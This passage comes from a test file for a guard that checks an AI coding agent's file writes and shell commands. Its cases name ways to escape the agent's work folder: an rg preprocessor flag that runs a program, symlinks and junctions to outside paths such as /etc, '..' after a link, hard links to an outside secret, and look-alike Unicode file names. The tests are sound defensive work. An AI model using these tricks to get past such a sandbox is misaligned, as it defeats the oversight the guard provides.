  assert.equal(judgeAct({ tool: 'Write', input: { file_path: 'real/x.md' }, cwd: work }).verdict, 'pass');
});

test('R5/1: in PowerShell only cmdlets and their aliases pass; a word that still holds a quote, or an unquoted * or ?, stops', () => {
  stoppedAs(powershell('rg \'"--pre=calc"\' .'), 'unsorted');
  for (const command of ['rg x .', 'grep x a', 'head a', 'tail a', 'wc a', 'stat a', 'touch x.md', 'whoami', 'basename a', 'dirname a', 'true', 'false', 'diff a b']) stoppedAs(powershell(command), 'unsorted');
  for (const command of ['Get-Content \'"x"\'', 'Get-Content "\'x\'"', 'Get-Content "a""b"', 'Get-Content \'a\'\'b\'', 'Get-ChildItem *', 'Get-ChildItem ?.md', 'dir *.md', 'ls a*', 'gci a?']) stoppedAs(powershell(command), 'unsorted');
  for (const command of ['Get-ChildItem', 'dir', 'ls', 'cat notes.md', 'echo hi', 'pwd', 'gci', 'gc notes.md', 'sls -Pattern "x" -Path a.txt', 'mkdir sub', 'md sub', 'dir "*.md"', 'Get-Content notes.md', 'Write-Output "hello"']) assert.equal(powershell(command).verdict, 'pass', command);
});

test('R5/3: rg with z in any group of short flags, and diff with l in one or --paginate in any shortened form, stop', () => {
  for (const command of ['rg -z x .', 'rg -iz x .', 'rg -zi x .', 'rg -nzi x .', 'rg --search-zip x .', 'diff -l a b', 'diff -ul a b', 'diff -lu a b', 'diff --paginate a b', 'diff --pag a b', 'diff --pa a b', 'diff --p a b']) stoppedAs(bash(command), 'unsorted');
  for (const command of ['rg -i x .', 'rg -n x .', 'rg -e z .', 'rg zebra .', 'diff -u a b', 'diff -r a b', 'diff -q a b', 'grep -rnz x .']) assert.equal(bash(command).verdict, 'pass', command);
});

// ---------- the sixth round: settings files, device names in every spelling, links ----------

test('R6/B1: a dot-folder or dot-file, and a short list of settings names, are never written; names that only contain them are', () => {
  for (const file of ['.vscode/tasks.json', '.vscode/x.md', '.env', '.env.md', '.editorconfig', '.github/workflows/x.yml', 'sub/.hidden/x.md', 'sub/.hidden.md', '.VSCode/a.md', '.husky/pre-commit.md', 'a/b/.c/d.md']) stoppedAs(write(file), 'unsorted');
  for (const file of ['package.json', 'Package.JSON', 'sub/package.json', 'package-lock.json', 'tsconfig.json', 'jsconfig.json', 'deno.json', 'composer.json', 'tasks.json', 'launch.json', 'settings.json', 'SETTINGS.JSON', 'devcontainer.json', 'docker-compose.yml', 'docker-compose.yaml', 'compose.yml', 'compose.yaml', 'pnpm-workspace.yaml', 'mkdocs.yml', 'sub/Compose.YML', 'package.json.', 'package.json ']) stoppedAs(write(file), 'unsorted');
  for (const file of ['notes.package.json.md', 'my.settings.json', 'package.json.md', 'tasks.md', 'my-compose.yml', 'docker-compose.notes.yml', 'a.b.md', 'sub/dir/x.md', 'dots.in.the.middle.md', 'x.md.']) assert.equal(write(file).verdict, 'pass', file);
  // The same for a folder to make, and the list holds for the final name only (a folder may be called what a file may not be).
  for (const command of ['mkdir .vscode', 'mkdir -p sub/.hidden', 'mkdir .HIDDEN', 'touch .env.md', 'touch sub/.x.md']) stoppedAs(bash(command), 'unsorted');
  for (const command of ['mkdir package.json', 'mkdir sub/new', 'touch notes.package.json.md']) assert.equal(bash(command).verdict, 'pass', command);
  for (const tool of ['Edit', 'MultiEdit']) stoppedAs(judgeAct({ tool, input: { file_path: '.vscode/tasks.json' }, cwd: CWD }), 'unsorted');
  stoppedAs(judgeAct({ tool: 'NotebookEdit', input: { notebook_path: '.vscode/n.json' }, cwd: CWD }), 'unsorted');
});

test('R6/B2: a device name is refused after the blanks and dots at the end of its stem are taken off, COM0, LPT0 and the superscript digits too', () => {
  for (const file of ['con .md', 'CON .txt', 'nul .md', 'aux. .md', 'prn  .csv', 'com1 .txt', 'lpt1 .log', 'com0.md', 'COM0', 'lpt0.md', 'LPT0.txt', 'com¹.md', 'com²', 'COM³.txt', 'lpt¹.md', 'lpt² .md', 'lpt³', 'sub/con .md/x.md', 'sub/lpt0/x.md']) stoppedAs(write(file), 'unsorted');
  for (const file of ['console.md', 'com10.txt', 'lpt10.md', 'com 1.md', 'com-1.md', 'lpt.md', 'comx.md', 'com⁴.md', 'a.con.md', 'x.lpt0.md']) assert.equal(write(file).verdict, 'pass', file);
  for (const command of ['mkdir lpt0', 'mkdir com²', 'mkdir sub/con ', 'touch lpt0.md']) stoppedAs(bash(command), 'unsorted');
});

test('R6/B3: a link on the way (also one that leads nowhere), and a file with a second hard link, are refused before a write; ordinary new places are not', (t) => {
  const base = tempFolder(t, 'hallward-links6-');
  const work = path.join(base, 'work');
  const outside = path.join(base, 'outside');
  fs.mkdirSync(path.join(work, 'real'), { recursive: true });
  fs.mkdirSync(outside, { recursive: true });
  fs.writeFileSync(path.join(outside, 'secret.md'), 'x');
  fs.writeFileSync(path.join(work, 'real', 'one.md'), 'x');
  // A link that stays inside the folder is still a link: refused, as target and as a folder on the way.
  fs.symlinkSync(path.join(work, 'real'), path.join(work, 'inside-link'), 'dir');
  fs.symlinkSync(path.join(work, 'real', 'one.md'), path.join(work, 'file-link.md'));
  // A dangling link, named like a plain file.
  fs.symlinkSync(path.join(base, 'nowhere', 'gone.md'), path.join(work, 'out.md'));
  fs.symlinkSync(path.join(outside, 'secret.md'), path.join(work, 'to-secret.md'));
  // A second hard link to a file (here, one that leads out of the folder).
  fs.linkSync(path.join(outside, 'secret.md'), path.join(work, 'real', 'hard.md'));
  for (const file of ['inside-link/x.md', 'inside-link/new/x.md', 'file-link.md', 'out.md', 'to-secret.md', 'real/hard.md', path.join(work, 'real', 'hard.md')]) {
    assert.equal(isInside(work, file), false, file);
    stoppedAs(judgeAct({ tool: 'Write', input: { file_path: file }, cwd: work }), 'unsorted');
  }
  assert.equal(isInside(work, 'inside-link', { folder: true }), false, 'a link is not a folder to make either');
  // Near misses: a file with one link, a new file, a new sub-folder, an existing folder, a folder made once more.
  for (const file of ['real/one.md', 'real/new.md', 'new-folder/deeper/x.md', 'fresh.md']) assert.equal(isInside(work, file), true, file);
  assert.equal(isInside(work, 'real', { folder: true }), true);
  assert.equal(judgeAct({ tool: 'Write', input: { file_path: 'new-folder/n.md' }, cwd: work }).verdict, 'pass');
  assert.equal(judgeAct({ tool: 'Write', input: { file_path: 'real/one.md' }, cwd: work }).verdict, 'pass');
});

// ---------- the guard round: more settings names, a look that never passes blind, and a link followed by .. ----------

test('G1: the build and setup files that were missing from the list are never written, in any case; names that only hold them still are', () => {
  const added = ['CMakeLists.txt', 'cmakelists.txt', 'sub/CMAKELISTS.TXT', 'CMakePresets.json', 'CMakeUserPresets.json', 'compose.override.yml', 'compose.override.yaml', 'docker-compose.override.yml', 'docker-compose.override.yaml', 'Docker-Compose.Override.YML', 'npm-shrinkwrap.json', 'mkdocs.yaml', 'pnpm-lock.yaml', 'CMakeLists.txt.', 'CMakeLists.txt '];
  for (const file of added) stoppedAs(write(file), 'unsorted');
  for (const command of ['touch CMakeLists.txt', 'touch sub/compose.override.yml', 'touch npm-shrinkwrap.json']) stoppedAs(bash(command), 'unsorted');
  for (const file of ['CMakeLists.md', 'notes.CMakeLists.txt', 'my-cmakepresets.json', 'compose.override.notes.yml', 'compose.overrides.yml', 'npm-shrinkwrap.md', 'mkdocs.yaml.md', 'pnpm-lock.md']) assert.equal(write(file).verdict, 'pass', file);
});

test('G2: a look that cannot find the run\'s own folder passes nothing (it used to pass blind)', (t) => {
  const gone = path.join(tempFolder(t, 'hallward-gone-'), 'not-made');
  assert.equal(isInside(gone, 'x.md'), false);
  assert.equal(isInside(gone, 'sub/x.md'), false);
  assert.equal(isInside(gone, 'sub', { folder: true }), false);
  stoppedAs(judgeAct({ tool: 'Write', input: { file_path: 'x.md' }, cwd: gone }), 'unsorted');
  stoppedAs(judgeAct({ tool: 'Bash', input: { command: 'touch x.md' }, cwd: gone }), 'unsorted');
});

test('G3: .. in a path is refused, because after a link the system goes to the link\'s parent and the look reads the path flat', (t) => {
  const base = tempFolder(t, 'hallward-dots-');
  const work = path.join(base, 'work');
  const outside = path.join(base, 'outside');
  fs.mkdirSync(path.join(work, 'real'), { recursive: true });
  fs.mkdirSync(path.join(outside, 'inner'), { recursive: true });
  fs.symlinkSync(path.join(outside, 'inner'), path.join(work, 'link'), 'dir');
  // The proof that the escape is real: the path is joined by hand, so the .. stays, and the system follows the link first.
  fs.writeFileSync(`${work}/link/../escape.md`, 'x');
  assert.equal(fs.existsSync(path.join(outside, 'escape.md')), true, 'the write went outside the folder');
  assert.equal(fs.existsSync(path.join(work, 'escape.md')), false);
  for (const file of ['link/../escape.md', 'real/../x.md', 'real\\..\\x.md', 'a/b/../../x.md', `${work}/link/../escape.md`, './../x.md', 'link/..']) {
    assert.equal(isInside(work, file), false, file);
    stoppedAs(judgeAct({ tool: 'Write', input: { file_path: file }, cwd: work }), 'unsorted');
  }
  for (const command of ['mkdir link/../x', 'touch real/../x.md']) stoppedAs(judgeAct({ tool: 'Bash', input: { command }, cwd: work }), 'unsorted');
  for (const file of ['x..md', 'a..b/x.md', 'real/x...md', 'real/x.md']) assert.equal(isInside(work, file), true, file);
});

test('G4: nothing that passes can make a link or a junction, or move a path: the look cannot be undone between the look and the write', () => {
  for (const command of ['ln -s /etc x', 'ln x y', 'mv a b', 'cp a b', 'cmd /c mklink /J x y', 'cmd /c mklink x y']) stoppedAs(bash(command), 'unsorted');
  for (const command of ['New-Item -ItemType Junction -Path x -Target y', 'New-Item -ItemType SymbolicLink -Path x -Value y', 'Move-Item a b', 'Rename-Item a b', 'mklink /J x y', 'cmd /c mklink /J x y']) stoppedAs(powershell(command), 'unsorted');
});

// ---------- the guard round, second reading ----------

test('G5: in PowerShell a comma makes one word a list of places, so mkdir and md with a comma stop; one plain place still passes', () => {
  for (const command of ['mkdir a,..\\x', 'md a,\\x', 'mkdir a,/x', 'md a,b', 'mkdir -Path a,b']) stoppedAs(powershell(command), 'unsorted');
  for (const command of ['mkdir sub', 'md sub', 'mkdir notes/sub']) assert.equal(powershell(command).verdict, 'pass', command);
});

test('G6: a folder that cannot be looked at for any reason but "not there" refuses the write', (t) => {
  if (typeof process.getuid === 'function' && process.getuid() === 0) { t.skip('a folder is never shut to the user root'); return; }
  const base = tempFolder(t, 'hallward-shut-');
  const work = path.join(base, 'work');
  fs.mkdirSync(path.join(work, 'shut'), { recursive: true });
  fs.mkdirSync(path.join(work, 'open'), { recursive: true });
  assert.equal(guard.staysInReally(work, path.join(work, 'open', 'x.md')), true);
  assert.equal(guard.staysInReally(work, path.join(work, 'new', 'deeper', 'x.md')), true, 'not there is not an error');
  fs.chmodSync(path.join(work, 'shut'), 0);
  try { assert.equal(guard.staysInReally(work, path.join(work, 'shut', 'x.md')), false); } finally { fs.chmodSync(path.join(work, 'shut'), 0o755); }
});

test('G7: the path key is the one of the tool, and two path keys that differ are never judged', () => {
  const run = (tool, input) => judgeAct({ tool, input, cwd: CWD });
  stoppedAs(run('NotebookEdit', { file_path: 'ok.md', notebook_path: '.vscode/n.json' }), 'unsorted');
  stoppedAs(run('NotebookEdit', { notebook_path: '.vscode/n.json' }), 'unsorted');
  stoppedAs(run('NotebookEdit', { file_path: 'ok.md', notebook_path: 'n.json' }), 'unsorted');
  stoppedAs(run('Write', { file_path: 'a.md', path: 'b.md' }), 'unsorted');
  stoppedAs(run('Write', { file_path: '.env.md', notebook_path: 'ok.md' }), 'unsorted');
  stoppedAs(run('NotebookEdit', { file_path: 'ok.md' }), 'unsorted');
  assert.equal(run('NotebookEdit', { notebook_path: 'n.json' }).verdict, 'pass');
  assert.equal(run('Write', { file_path: 'a.md', path: 'a.md' }).verdict, 'pass');
  assert.equal(run('Write', { file_path: 'a.md' }).verdict, 'pass');
});

test('G8: a name is compared after letters that Windows may fold to plain ones are folded (taſks.json is tasks.json); the new deploy names are refused', () => {
  for (const file of ['taſks.json', 'TAſKS.json', 'tsconfıg.json', 'ſettings.json', 'vercel.json', 'firebase.json', 'wrangler.json', 'docker-bake.json', 'Vercel.JSON']) stoppedAs(write(file), 'unsorted');
  for (const file of ['taſks.md', 'ſ.md', 'vercel.md', 'wrangler.toml.md']) assert.equal(write(file).verdict, 'pass', file);
});
